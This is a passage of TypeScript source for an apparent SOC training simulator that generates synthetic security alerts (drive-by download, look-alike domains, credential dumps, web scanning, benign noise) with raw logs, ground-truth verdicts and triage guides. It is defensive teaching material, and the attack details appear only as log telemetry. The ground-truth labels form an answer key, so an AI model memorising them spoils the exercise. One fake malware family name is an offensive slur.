      hostname: pick(WORKSTATIONS), username: pick(USERNAMES),
      rawLog: `ts=${logTs(8)} rule=IAM-LOCKOUT-03 user=${pick(USERNAMES)} failures=${smallCount} window=10m src=${pick(INTERNAL_IPS)} account_age_days=0 hr_start_date=today helpdesk=SD-${ticketNo} "new laptop password setup" pattern=single_user_repeat`,
      mitreId: 'T1110.001', mitreName: 'Brute Force: Password Guessing', mitreTactic: 'Credential Access',
      groundTruth: 'False Positive',
      triageGuide: 'Lockout rules cannot tell a first-day typo from a password guess. Check the account age (provisioned today?), the failure pattern (same user repeated = typo; many users = spray), and whether a helpdesk ticket predates the lockout.',
      why: 'Day-one password typos by a single new-hire account with an open helpdesk ticket. The brute-force rule keys on failure count alone — onboarding days generate this pattern every time.',
      actions: ['Check account age and HR start date', 'Confirm single-user failure pattern (not a spray)', 'Match the helpdesk ticket timestamp', 'Close as onboarding-day typos; note for tuning'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'patch-wave-fleet', type: 'SIEM Noise', source: 'EDR', severity: 'Medium', weight: 7,
    gen: () => {
      const hitCount = rr(40,260)
      const tinyCount = rr(1,4)
      return {
      type: 'SIEM Noise', source: 'EDR', severity: 'Medium',
      title: pickBag('patch-wave-fleet', [
      'Fleet-wide deployment pipeline execution',
      'SCCM patch ring executing PowerShell across the fleet',
      'Mass PowerShell wave from the software-deployment service',
      'Deployment-service script wave during the maintenance window',
      'Software pipeline running scripts on many endpoints',
    ]),
      description: `Rule EDR-MASS-SCRIPT-02: software-deployment service executed PowerShell on ${hitCount} endpoints within 15 minutes. All executions descend from the SCCM distribution service with publisher "${pick(['dist.corp.example', 'sccm.corp.example'])}"; the window matches maintenance ring ${tinyCount} of the current patch cycle.`,
      srcIP: pick(INTERNAL_IPS), dstIP: '10.0.3.15', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: pick(WORKSTATIONS), username: 'svc_sccm',
      rawLog: `ts=${logTs(3)} rule=EDR-MASS-SCRIPT-02 parent=sccm_distribution_service.exe hosts=${hitCount} window=15m publisher="dist.corp.example" signature=verified ring=${tinyCount} cycle=patch_tuesday decoded_intent="Install-SoftwareUpdate" fleet_scope=ring_${tinyCount}`,
      mitreId: 'T1059.001', mitreName: 'Command & Scripting Interpreter: PowerShell', mitreTactic: 'Execution',
      groundTruth: 'Benign True Positive',
      triageGuide: 'Mass scripting is hostile until proven operational. Verify the parent service identity (SCCM distribution, not a jumped Office process), the publisher signature, and the host count against the maintenance-ring size. One endpoint outside the ring changes the disposition.',
      why: 'A correctly firing mass-execution detection whose source is the sanctioned deployment pipeline inside a scheduled maintenance ring. Fleet-wide scale with verified publisher context is change management, not compromise.',
      actions: ['Confirm parent is the SCCM distribution service', 'Verify publisher signature on a sample host', 'Cross-check host count against ring size', 'Close as patch-cycle deployment, ring documented'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'cdn-intel-stale', type: 'SIEM Noise', source: 'Web Proxy', severity: 'High', weight: 6,
    gen: () => {
      const smallCount = rr(8,20)
      const hitCount = rr(30,300)
      return {
      type: 'SIEM Noise', source: 'Web Proxy', severity: 'High',
      title: 'CDN node hit on stale threat-intel entry',
      description: `Proxy correlation matched ${pick(EXTERNAL_IPS)} (CDN edge for a major provider) against a threat feed entry ${smallCount} months old. ${hitCount} users reached the same edge this hour; the feed entry predates a sinkhole operation that released the range. whois shows the current registrant as the CDN provider.`,
      srcIP: pick(EXTERNAL_IPS), dstIP: pick(INTERNAL_IPS), srcPort: 443, dstPort: eport(), protocol: 'HTTPS',
      hostname: 'proxy-gw-01', username: pick(USERNAMES),
      rawLog: `ts=${logTs(1)} proxy user=${pick(USERNAMES)} dst=${pick(EXTERNAL_IPS)} sni=cdn-${hex(6)}.akamaiedge-example.net feed_match=age_${smallCount}m feed_verdict="c2 (historic)" users_same_edge=${hitCount} whois_registrant="cdn provider" sinkhole_release="range returned to provider" confidence=feed_stale`,
      mitreId: 'T1071.001', mitreName: 'Application Layer Protocol: Web Protocols', mitreTactic: 'Command and Control',
      groundTruth: 'False Positive',
      triageGuide: 'A High severity from a feed match deserves a real look — context decides. Check the feed entry age and history (was the range part of a sinkhole release?), how many users hit the same edge (CDN scale vs targeted beaconing), and the SNI actually served. Beaconing to a dead C2 does not carry a thousand users on one edge node.',
      why: 'The IP matched a historic feed entry, but the range was released back to the CDN provider after a sinkhole operation and now serves mainstream content to hundreds of users. Stale intel on shared infrastructure — the classic feed-hygiene false positive.',
      actions: ['Check feed entry age and sinkhole-release history', 'Count distinct users on the same edge node', 'Verify the served SNI is the mainstream CDN domain', 'Report the stale entry to the feed owner for hygiene'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'crm-quarter-export', type: 'SIEM Noise', source: 'SaaS Security', severity: 'Medium', weight: 6,
    gen: () => {
      const count = rr(8,60)
      const hitCount = rr(20,300)
      return {
      type: 'SIEM Noise', source: 'SaaS Security', severity: 'Medium',
      title: 'Large CRM export by sales operations',
      description: `Rule SAAS-DL-EXCESS-05: ${pick(USERNAMES)} exported ${count}k records (${hitCount} MB CSV) from the CRM in one pull. The user is the sales-operations manager; quarterly board reporting is due this week and the same export size ran last quarter. Data stays inside the sanctioned tenant; no sharing-policy change.`,
      srcIP: pick(INTERNAL_IPS), dstIP: '10.0.1.30', srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: pick(WORKSTATIONS), username: pick(USERNAMES),
      rawLog: `ts=${logTs(10)} rule=SAAS-DL-EXCESS-05 app=crm tenant=corp user=${pick(USERNAMES)} role=sales_ops_manager records=${count}k size_mb=${hitCount} export_scope="own team pipeline" quarterly_pattern=matches_prior_quarter board_reporting=due_this_week sharing_change=none`,
      mitreId: 'T1567', mitreName: 'Exfiltration Over Web Service', mitreTactic: 'Exfiltration',
      groundTruth: 'False Positive',
      triageGuide: 'Size rules need ownership context. Check the user role (sales ops?), whether the export scope is their own team pipeline, and whether the same volume pattern recurs on the quarterly cadence. Insiders take quietly; board reporting is loud and scheduled.',
      why: 'A scheduled quarterly reporting export by the sanctioned role, matching the prior quarter volume exactly, with no sharing-policy change. The rule fires on record count and ignores role and cadence.',
      actions: ['Verify role and export scope (own pipeline)', 'Compare volume against prior-quarter exports', 'Confirm no sharing-policy or forwarding changes', 'Close as quarterly reporting; whitelist pattern review'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'mail-autoresponder-links', type: 'SIEM Noise', source: 'Email Gateway', severity: 'Low', weight: 6,
    gen: () => {
      const hitCount = rr(60,400)
      return {
      type: 'SIEM Noise', source: 'Email Gateway', severity: 'Low',
      title: 'Autoresponder wave tripping phish heuristics',
      description: `Heuristic EGW-PHISH-04 flagged ${hitCount} outbound auto-responses ("out of office", calendar accepts) containing the corporate SSO link and an attachment. All senders are internal, SPF/DKIM aligned; the wave tracks a company-wide town-hall invite sent to the all-staff list.`,
      srcIP: '10.0.1.5', dstIP: 'internal', srcPort: 25, dstPort: null, protocol: 'SMTP',
      hostname: 'mail-gateway', username: pick(USERNAMES),
      rawLog: `ts=${logTs(2)} gw=egw-01 rule=EGW-PHISH-04 direction=outbound autos=${hitCount} senders=internal spf=pass dkim=pass links="sso.corp.example" attach="calendar.ics" trigger="link+attachment" root_cause="all-staff town-hall invite" list=all_staff`,
      mitreId: 'T1566.001', mitreName: 'Spearphishing Attachment', mitreTactic: 'Initial Access',
      groundTruth: 'False Positive',
      triageGuide: 'Direction and authentication decide this one. The wave is OUTBOUND, every sender is internal and aligned, and the link is the corporate SSO domain. Find the root cause (all-staff invite) that explains the volume, then check a sample of the autoresponses for anything off-pattern.',
      why: 'An all-staff town-hall invite generated a wave of internal, authenticated autoresponses that superficially match link+attachment phish heuristics. The heuristic lacks direction and sender-reputation context.',
      actions: ['Confirm direction is outbound and senders internal', 'Verify the link domain is corporate-owned', 'Identify the all-staff invite as the root cause', 'Close as autoresponder wave; suggest direction-aware tuning'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'legacy-scanner-bug', type: 'SIEM Noise', source: 'IDS/IPS', severity: 'Low', weight: 6,
    gen: () => {
      const eventCount = rr(2010000,2099999)
      const eventCount2 = rr(200,3000)
      const ticketNo = rr(10000,99999)
      return {
      type: 'SIEM Noise', source: 'IDS/IPS', severity: 'Low',
      title: 'Legacy IDS signature misfiring on heartbeat traffic',
      description: `Signature ${eventCount} fired ${eventCount2} times on keepalive traffic between ${pick(INTERNAL_IPS)} and the monitoring appliance — the pattern matches a 2019-era exploit that shipped in the heartbeat protocol. The peer is the sanctioned observability agent; vendor KB${ticketNo} documents this signature-protocol collision with a recommended signature disable.`,
      srcIP: pick(INTERNAL_IPS), dstIP: '10.0.3.20', srcPort: eport(), dstPort: 8125, protocol: 'TCP',
      hostname: 'obs-appliance-01', username: 'svc_observability',
      rawLog: `ts=${logTs(4)} ids sig=${eventCount} "EXPLOIT 2019 proto heartbeat malformed" src=${pick(INTERNAL_IPS)} dst=10.0.3.20:8125 count=${eventCount2} peer="observability agent" agent_verified=true vendor_kb=KB${ticketNo} recommendation="disable signature (documented FP)"`,
      mitreId: 'T1203', mitreName: 'Exploitation for Client Execution', mitreTactic: 'Execution',
      groundTruth: 'False Positive',
      triageGuide: 'Volume from one signature on one flow pair is a tuning problem, not an attack wave. Confirm the destination is the sanctioned observability appliance, the peer agent is verified, and the vendor KB covers this exact signature on this protocol. Then verify the agent version is patched anyway — trust, but patch.',
      why: 'The 2019-exploit signature pattern-collides with the observability agent\'s heartbeat framing. The vendor documents the collision and recommends disabling the signature — a rule-quality false positive, not exploitation.',
      actions: ['Confirm destination is the sanctioned appliance', 'Match vendor KB against signature + protocol', 'Verify agent version is current (defense in depth)', 'Apply the KB recommendation and document the tuning'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
]

// ============================================================
// v16 PLAYBOOK-COMPLETION EXPANSION — the last uncovered
// scenarios from the Ultimate SOC Analyst Playbook (45-scenario
// catalog). v14 covered 15; these five close the remaining gaps:
//   #11 Firewall Blocking Repeated Attempts
//   #21 File Downloaded and Executed (drive-by)
//   #23 Regular External Connections (benign beacon lookalike)
//   #41 Abnormal User Behavior (approved off-hours admin)
//   #6  Antivirus Malware Detection (auto-quarantined)
// ============================================================
const PLAYBOOK_V16_TEMPLATES: AlertTemplate[] = [
  {
    key: 'fw-block-flood', type: 'Reconnaissance', source: 'Firewall', severity: 'Low', weight: 6,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const intIp = int(ctx)
      const eventCount = rr(1200,4800)
      const count = rr(15,90)
      const count2 = rr(30,120)
      return {
      type: 'Reconnaissance', source: 'Firewall', severity: 'Low',
      title: `Multiple Denied Inbound Connection Attempts (${eventCount} Events)`,
      description: `Perimeter NGFW denied ${eventCount} inbound connection attempts from a single external IP over ${count} minutes: a vertical sweep of ${count2} ports (21, 22, 23, 445, 1433, 3306, 3389 families) against the DMZ segment. EVERY logged action is deny — zero allows. GreyNoise identifies the source as a known mass-scanner.`,
      srcIP: extIp, dstIP: intIp, srcPort: eport(), dstPort: 3389, protocol: 'TCP',
      hostname: 'perimeter-fw-01', username: 'anonymous',
      rawLog: `ts=${logTs(4)} fw action=DENY src=${extIp} dst=${intIp} dport=${pick([21, 22, 445, 1433, 3306, 3389])} proto=tcp | total_denies=${eventCount} window_min=${count} distinct_ports=${count2} sweep=vertical allow_count=0 rule="block-inbound-all" greynoise="known mass-scanner" abuseipdb_conf=${rr(80, 99)} tag=port_sweep`,
      mitreId: 'T1595.002', mitreName: 'Active Scanning: Vulnerability Scanning', mitreTactic: 'Reconnaissance',
      groundTruth: 'True Positive',
      triageGuide: 'The firewall is DOING ITS JOB — but your verification is the case here: confirm allow_count is truly 0 (one allow converts recon into breach access), check whether any rule was hit repeatedly (a targeted service), and blacklist the source. Watch for a low-and-slow follow-up: the same actor returning at one port a day evades threshold alerts.',
      why: 'Mass port sweeps from known-scanner infrastructure are constant internet background noise — but they still get a documented verdict, a blacklist entry and a watchlist rule, because the SAME source frequently returns with an exploit once it has mapped an exposed service.',
      actions: ['Verify allow_count = 0 across the full sweep window (breach check)', 'Blacklist the source IP at the edge + add a 30-day watchlist rule', 'Confirm no exposed-service rule matched repeatedly (targeting check)', 'Report the source to the threat-tracking interface', 'Schedule a broader low-and-slow sweep search for this source'],
      enrichment: enrichmentFor('scanner'),
      }
    },
  },
  {
    key: 'file-download-execute', type: 'Malware', source: 'EDR', severity: 'High', weight: 9,
    gen: (ctx) => {
      const sha = hex(64)
      const fname = 'flash_player_update.exe'
      const extIp = ext(ctx)
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      const prevalence = rr(1, 2)
      return {
      type: 'Malware', source: 'EDR', severity: 'High',
      title: 'Browser downloaded and executed unsigned payload (drive-by pattern)',
      description: `EDR flagged ${fname} written to Downloads and executed ${rr(2, 40)} seconds later on ${victimHost} — parent process chrome.exe, no user double-click recorded in the interval (drive-by or blind-run pattern). The binary is UNSIGNED, prevalence ${prevalence}/1,000 hosts, and proxy telemetry shows the GET that fetched it from an uncategorized ad-tech domain. Post-execution: outbound TLS to a fresh domain and a Run-key write attempt.`,
      srcIP: int(ctx), dstIP: extIp, srcPort: eport(), dstPort: 443, protocol: 'TCP',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(3)} edr host=${victimHost} proc="${fname}" pid=${rr(1000, 9999)} parent="chrome.exe" path="C:\\\\Users\\\\${victimUser}\\\\Downloads\\\\" sha256=${sha} signed=false prevalence="${prevalence}/1000" action=executed | proxy: ts=${logTs(3)} GET "hxxp://${dom(ctx)}/dl/${fname}" bytes_out=0 bytes_in=${rr(180000, 900000)} verdict="uncategorized-adtech" | post_exec: tls="${extIp}:443 (fresh domain, ${rr(1, 6)}d)" runkey_write="HKCU\\\\...\\\\Run: FlashHelper"`,
      mitreId: 'T1189', mitreName: 'Drive-by Compromise', mitreTactic: 'Initial Access',
      groundTruth: 'True Positive',
      triageGuide: 'Browser-as-parent is the tell: a real installer has setup/authenticode context, not chrome.exe spawning from Downloads. Timeline the chain (proxy GET → file write → execute → post-exec C2), sandbox the hash, and treat the Run-key write as persistence-in-progress. The user may not know anything happened.',
      why: 'The download-to-execution gap of seconds with chrome.exe as parent means the user never made an informed choice — malvertising or an exploited page delivered and ran the payload. Unsigned + virgin prevalence + immediate C2 + persistence attempt completes the intrusion picture.',
      actions: ['Isolate the host (post-exec C2 = live intrusion)', 'Sandbox the hash + block it estate-wide; extract C2 config', 'Remove the Run-key persistence + kill the process tree', 'Proxy-block the delivery domain + hunt the URL across the estate', 'Check other hosts that fetched the same delivery URL'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'scheduled-egress-lookalike', type: 'Beacon Pattern', source: 'NDR', severity: 'Low', weight: 5,
    gen: (ctx) => {
      const dst = `backup-vendor-${rr(1, 3)}.cloud.example`
      const intIp = int(ctx)
      const victimHost = wkst(ctx)
      const durationH = rr(6, 20)
      return {
      type: 'Beacon Pattern', source: 'NDR', severity: 'Low',
      title: 'Periodic 300-Second Outbound Connection Cadence',
      description: `NDR beacon analytics flagged ${victimHost} contacting the same external endpoint (${dst}) every 300 seconds with 0-second jitter over ${durationH} hours. The detector cannot see process attribution — cadence alone also fits C2 timers. EDR must attribute the socket to a process before anyone calls this hostile.`,
      srcIP: intIp, dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: victimHost, username: 'SYSTEM',
      rawLog: `ts=${logTs(2)} ndr beacon src=${intIp} dst="${dst}" interval_s=300 jitter=0.0 duration_h=${durationH} conns=${rr(72, 240)} payload="identical 1.2KB GET" tls_cn="${dst}" dst_asn="AS${rr(20000, 40000)} (vendor-owned)" match="periodic_get" confidence="medium"`,
      mitreId: 'T1071.001', mitreName: 'Application Layer Protocol: Web Protocols', mitreTactic: 'Command and Control',
      groundTruth: 'Benign True Positive',
      triageGuide: 'Jitter analysis alone can NEVER convict — perfect cadence is a software timer and both C2 and backup agents run on timers. Attribute the socket: EDR shows the connecting process is the vendor backup agent (service account, verified install), the cert CN matches the vendor, and the ASN is theirs. Document the authorization evidence and close.',
      why: 'The detection is CORRECT — the pattern really is a fixed-interval software heartbeat. It is authorized because the process is the enrolled backup agent and the destination is the vendor\u2019s own infrastructure. A benign true positive, documented so the next analyst does not re-investigate it — and tuned so the vendor endpoint is allowlisted.',
      actions: ['Attribute the socket to a process via EDR (connecting process + service account)', 'Verify TLS certificate CN + destination ASN ownership (vendor check)', 'Cross-check the host against the backup-software inventory', 'Close as authorized activity, citing the process + vendor evidence', 'Allowlist the vendor endpoint so future shifts skip re-triaging it'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'offhours-admin-session', type: 'UEBA Anomaly', source: 'UEBA', severity: 'Medium', weight: 4,
    gen: (ctx) => {
      const chg = `CHG-${rr(20000, 29999)}`
      const victimUser = user(ctx)
      const windowMin = rr(40, 120)
      return {
      type: 'UEBA Anomaly', source: 'UEBA', severity: 'Medium',
      title: 'Off-Hours Privileged VPN Session Touching 14 Servers',
      description: `UEBA flagged ${victimUser} (infrastructure admin): VPN login at 02:10 local from a residential IP, then SMB/WinRM sessions to 14 servers in ${windowMin} minutes — first off-hours server-touch pattern in the account\u2019s 14-month baseline. The model has no change-calendar context, so authorization must be verified by a human before any action.`,
      srcIP: ext(ctx), dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'vpn-gateway-01', username: victimUser,
      rawLog: `ts=${logTs(1)} ueba user=${victimUser} event=offhours_deviation vpn_login=02:10 local geo="${pick(['home ISP (residential ASN)', 'home ISP (residential ASN)'])}" servers_touched=14 window_min=${windowMin} protocols="SMB,WinRM" baseline="14mo — never off-hours, avg 3 servers/day" mfa=passed device=managed bastion=session_recorded ticket_check=MANUAL`,
      mitreId: 'T1133', mitreName: 'External Remote Services', mitreTactic: 'Initial Access',
      groundTruth: 'Benign True Positive',
      triageGuide: 'Everything here is ALSO what an admin account looks like after credential theft — so verify, never assume: check the change calendar for an approved emergency window, confirm MFA/device posture on the VPN session, and spot-check one bastion session recording against the ticket scope. Match found → document as benign true positive.',
      why: 'The activity is real and the detection is correct — off-hours mass server access is exactly what UEBA should surface. It is authorized because approved emergency change ' + chg + ' covers the patching window, the account passed MFA from a managed device, and the bastion recording matches the ticket scope. The lesson: authorization evidence converts an alarming anomaly into documented normal.',
      actions: ['Check the change calendar for an approved window covering 02:10 (found: ' + chg + ')', 'Confirm MFA + managed-device posture on the VPN session', 'Spot-check one bastion recording against the ticket scope', 'Close as authorized activity, citing the change record', 'Tune UEBA: join the change calendar so approved windows suppress this class of alert'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
  {
    key: 'av-quarantine', type: 'Malware', source: 'EDR', severity: 'Low', weight: 6,
    gen: (ctx) => {
      const sha = hex(64)
      const fname = `invoice_scanner_${rr(100, 999)}.exe`
      const victimHost = wkst(ctx)
      const victimUser = user(ctx)
      return {
      type: 'Malware', source: 'EDR', severity: 'Low',
      title: 'Endpoint AV Quarantine Event — Remediation Verification',
      description: `Windows Defender detected and QUARANTINED ${fname} (Trojan:Win32/Wacatac, sha256 ${sha.slice(0, 16)}…) as ${victimUser} downloaded it on ${victimHost}. Quarantine succeeded on first attempt; no post-quarantine execution recorded. The alert is low-severity BECAUSE remediation held — the investigation now proves it STAYS that way.`,
      srcIP: int(ctx), dstIP: ext(ctx), srcPort: eport(), dstPort: 443, protocol: 'TCP',
      hostname: victimHost, username: victimUser,
      rawLog: `ts=${logTs(7)} defender host=${victimHost} user=${victimUser} threat="Trojan:Win32/Wacatac!ml" file="${fname}" sha256=${sha} action=quarantined status=succeeded post_scan=clean reinfection=none(24h) origin="email attachment download (Outlook)" engines=${rr(40, 60)}/72 vt_first_seen="${rr(30, 300)}d ago" family_prevalence="common"`,
      mitreId: 'T1204.002', mitreName: 'User Execution: Malicious File', mitreTactic: 'Execution',
      groundTruth: 'True Positive',
      triageGuide: '"Detected" and "remediated" are different claims. Verify the action was quarantine (not merely detect), confirm no execution events AFTER the AV event, scan for re-infection over the next 24h, and find how it arrived — the delivery vector decides whether one user got phished or a campaign is landing.',
      why: 'The AV did its job, but commodity malware delivered by email campaigns rarely lands on exactly one host. A confirmed quarantine still requires the estate-wide hash sweep and a delivery-vector check — otherwise the same attachment is sitting unread in twelve other mailboxes.',
      actions: ['Confirm action=quarantined succeeded and no execution followed the detection', 'Hash-hunt the estate for the same file on other hosts', 'Trace the delivery vector (email message trace / download source)', 'Purge the original message from other mailboxes if delivered', 'Close with 24h re-infection watch confirmed clean'],
      enrichment: enrichmentFor('clean'),
      }
    },
  },
]

// ============================================================
// v24 TACTIC GAP FILL — the audit found the library overweight in
// Initial Access / Execution / C2 and nearly empty in Resource
// Development (0), Reconnaissance (2), Discovery (2), Collection
// (2), Privilege Escalation (2) and Impact (3). These 24 templates
// rebalance the ATT&CK coverage so the queue, the training lab and
// the hunt estate exercise the FULL attack lifecycle.
// ============================================================
const GAPFILL_V24_TEMPLATES: AlertTemplate[] = [
  // ---- Resource Development (was: 0) ----
  {
    key: 'rd-lookalike-domain', type: 'Infrastructure', source: 'Threat Intel', severity: 'Medium', weight: 4,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const attackerDomain = dom(ctx)
      const tinyCount = rr(1,6)
      return {
      type: 'Infrastructure', source: 'Threat Intel', severity: 'Medium',
      title: 'Look-alike domain registered against the corporate brand',
      description: `A domain visually imitating the corporate brand (${attackerDomain} vs corp.example) was registered ${tinyCount} day(s) ago through a bulk registrar with WHOIS privacy. DNS shows no mail records but an A record pointing to a bulletproof host — staging behavior for phishing or C2.`,
      srcIP: '0.0.0.0', dstIP: extIp, srcPort: 0, dstPort: 53, protocol: 'DNS',
      hostname: 'intel-feed', username: 'n/a',
      rawLog: `ts=${logTs(50)} feed="newly-registered-domains" domain="${attackerDomain}" registered_days=${tinyCount} registrar="bulk-reg" whois="privacy" mx="none" a_record="${extIp}" brand_distance="1-edit" verdict="targeting" tags="brand-impersonation,staging"`,
      mitreId: 'T1583.001', mitreName: 'Acquire Infrastructure: Domains', mitreTactic: 'Resource Development',
      groundTruth: 'True Positive',
      triageGuide: 'This is pre-attack infrastructure, not an intrusion yet: preemptively block the domain at DNS/proxy/email, check whether ANY internal host has already resolved it (that changes the priority), and file it to the blocklist feed.',
      why: 'A one-edit brand look-alike registered days ago with privacy-shielded WHOIS and no mail records is textbook adversary staging. Blocking before the first spearphish costs nothing; reacting after costs an incident.',
      actions: ['Block domain at DNS resolver, proxy and email gateway', 'Search resolver/proxy logs for prior lookups (who already touched it?)', 'Add domain to the TI blocklist feed for the whole estate', 'Alert the brand-protection/abuse contact if impersonation is confirmed'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'rd-vps-staging', type: 'Infrastructure', source: 'Threat Intel', severity: 'Medium', weight: 3,
    gen: (ctx) => {
      const extIp = ext(ctx)
      return {
      type: 'Infrastructure', source: 'Threat Intel', severity: 'Medium',
      title: 'Freshly provisioned VPS exhibiting C2 staging behavior',
      description: `A VPS spun up ${rr(1, 3)} day(s) ago on a budget provider opened TLS listeners on non-standard ports ${rr(2, 6)} hours after provisioning and now serves an encrypted payload at a fixed path — pattern matches staged command-and-control infrastructure seen in prior campaigns.`,
      srcIP: '0.0.0.0', dstIP: extIp, srcPort: 0, dstPort: 443, protocol: 'HTTPS',
      hostname: 'intel-feed', username: 'n/a',
      rawLog: `ts=${logTs(80)} feed="c2-tracker" ip="${extIp}" provider="budget-vps" age_hours=${rr(24, 96)} tls_ports="${rr(8443, 9443)},${rr(443, 443)}" path="/gate" cert="self-signed, CN=${dom(ctx)}" ja3_digest_match="prior-campaign" verdict="staging"`,
      mitreId: 'T1583.004', mitreName: 'Acquire Infrastructure: Server', mitreTactic: 'Resource Development',
      groundTruth: 'True Positive',
      triageGuide: 'Correlate the IP against proxy, firewall and DNS logs for the last 30 days — zero sightings means you blocked it in time; any sighting means an endpoint already called it and you have an incident.',
      why: 'Fresh infrastructure with self-signed certs and C2-style paths is the factory that produces next week\'s incidents. Tracking it turns a reactive SOC into a proactive one — block the IP before a host ever dials it.',
      actions: ['Block the IP at the perimeter for all outbound traffic', 'Retro-hunt 30 days of proxy/DNS/flow logs for the IP', 'Add to TI blocklist + share with the ISAC if campaign-linked', 'Note the JA3/TLS fingerprint for proactive NDR matching'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'rd-compromised-account', type: 'Account Compromise', source: 'Threat Intel', severity: 'Medium', weight: 3,
    gen: (ctx) => {
      const victimUser = user(ctx)
      return {
      type: 'Account Compromise', source: 'Threat Intel', severity: 'Medium',
      title: 'Corporate email address surfaced in credential resale dump',
      description: `A monitored credential-dump channel listed ${victimUser}@corp.example with a plaintext password matching a hash seen in prior breaches. The account is still active and has a successful sign-in within the last ${rr(2, 20)} days.`,
      srcIP: ext(ctx), dstIP: int(ctx), srcPort: 0, dstPort: 443, protocol: 'HTTPS',
      hostname: 'intel-feed', username: victimUser,
      rawLog: `ts=${logTs(120)} feed="credential-monitor" email="${victimUser}@corp.example" breach="combo-list-2026-11" password_hash="${hex(16)}…" match="internal-hash-corpus" last_signin_days=${rr(0, 20)} mfa="enrolled" risk="active-credential"`,
      mitreId: 'T1586.002', mitreName: 'Compromise Accounts: Email Accounts', mitreTactic: 'Resource Development',
      groundTruth: 'True Positive',
      triageGuide: 'The credential is burned whether or not the attacker has used it yet: reset the password, revoke sessions and refresh tokens, then review the account\'s recent sign-in and mailbox-rule activity for evidence they already got in.',
      why: 'An actively traded credential is adversary capability development — they acquire, verify and stockpile access before using it. Resetting before use is a free win; after use it is an investigation.',
      actions: ['Force password reset + revoke sessions/refresh tokens', 'Review sign-in history and mailbox rules on the account', 'Check for MFA-fatigue prompts in the last 7 days', 'Add the user to a 30-day elevated-monitoring watchlist'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'rd-loader-tooling', type: 'Tooling', source: 'Threat Intel', severity: 'Low', weight: 9,
    gen: (ctx) => {
      const attackerDomain = dom(ctx)
      const smallCount = rr(2,9)
      const smallCount2 = rr(3,12)
      return {
      type: 'Tooling', source: 'Threat Intel', severity: 'Low',
      title: 'Known malware loader family observed on tracking infrastructure',
      description: `Threat-intel tracking flagged ${attackerDomain} actively serving a loader family used in ${smallCount} campaigns this quarter. The payload hash corpus now includes ${smallCount2} new samples — proactive blocking candidates for the estate.`,
      srcIP: '0.0.0.0', dstIP: ext(ctx), srcPort: 0, dstPort: 443, protocol: 'HTTPS',
      hostname: 'intel-feed', username: 'n/a',
      rawLog: `ts=${logTs(200)} feed="malware-tracker" domain="${attackerDomain}" family="loader-${pick(['ebatz', 'pidor', 'msil'])}" samples=${smallCount2} campaigns=${smallCount} delivery="seo-poison,fake-installer" verdict="distribute" confidence=${rr(72, 96)}`,
      mitreId: 'T1588.001', mitreName: 'Obtain Capabilities: Malware', mitreTactic: 'Resource Development',
      groundTruth: 'True Positive',
      triageGuide: 'No internal host is implicated yet — this is a blocking opportunity: add the domain and sample hashes to the EDR blocklist and check proxy logs for accidental contact.',
      why: 'Loader distribution sites have a short life; blocking them within hours prevents the drive-by and fake-installer campaigns they serve. Intel-only alerts like this are the cheapest containment the SOC ever does.',
      actions: ['Block domain + sample hashes estate-wide (EDR global blocklist)', 'Check proxy/DNS logs for any internal contact', 'Feed hashes to the detection-engineering backlog for YARA', 'Track the family in the weekly intel brief'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  // ---- Reconnaissance (was: 2) ----
  {
    key: 'recon-web-scanning', type: 'Reconnaissance', source: 'WAF', severity: 'Low', weight: 5,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const eventCount = rr(400,3000)
      const smallCount = rr(4,20)
      return {
      type: 'Reconnaissance', source: 'WAF', severity: 'Low',
      title: 'External scanner fingerprinting public web applications',
      description: `WAF flagged ${eventCount} requests from one external IP across ${smallCount} public web apps in ${rr(15, 90)} minutes — rotating user-agents, probing /wp-admin, /.env, /.git and API docs paths. No exploitation payloads yet; this is mapping, not breaching.`,
      srcIP: extIp, dstIP: int(ctx), srcPort: eport(), dstPort: 443, protocol: 'HTTPS',
      hostname: 'waf-edge', username: 'n/a',
      rawLog: `${logTs(15)} WAF src="${extIp}" requests=${eventCount} targets=${smallCount} paths="/wp-admin,/.env,/.git/config,/actuator,/api-docs" uas="${rr(6, 15)} distinct" rate="${rr(20, 90)}/min" exploit_sigs="none" action="log"`,
      mitreId: 'T1595.002', mitreName: 'Active Scanning: Vulnerability Scanning', mitreTactic: 'Reconnaissance',
      groundTruth: 'True Positive',
      triageGuide: 'Recon precedes exploitation — check whether the same IP later shifted to exploit signatures on ANY edge asset, and confirm the probed paths actually returned 200s (information leakage). Rate-limit or block.',
      why: 'Scanning is the adversary shopping for a door. The response cost is one blocklist entry today versus an exploited .env leak or unpatched admin panel next week.',
      actions: ['Block/rate-limit source IP at WAF and edge firewall', 'Verify probed paths returned 404/403 (no .env or .git exposure)', 'Correlate the IP against other perimeter logs for exploit attempts', 'Add to the recurring perimeter scanner watchlist'],
      enrichment: enrichmentFor('malicious'),
      }
    },
  },
  {
    key: 'recon-ip-sweep', type: 'Reconnaissance', source: 'Firewall', severity: 'Low', weight: 5,
    gen: (ctx) => {
      const extIp = ext(ctx)
      const hitCount = rr(80,250)
      const smallCount = rr(5,30)
      return {
      type: 'Reconnaissance', source: 'Firewall', severity: 'Low',
      title: 'External actor sweeping the public IP range',
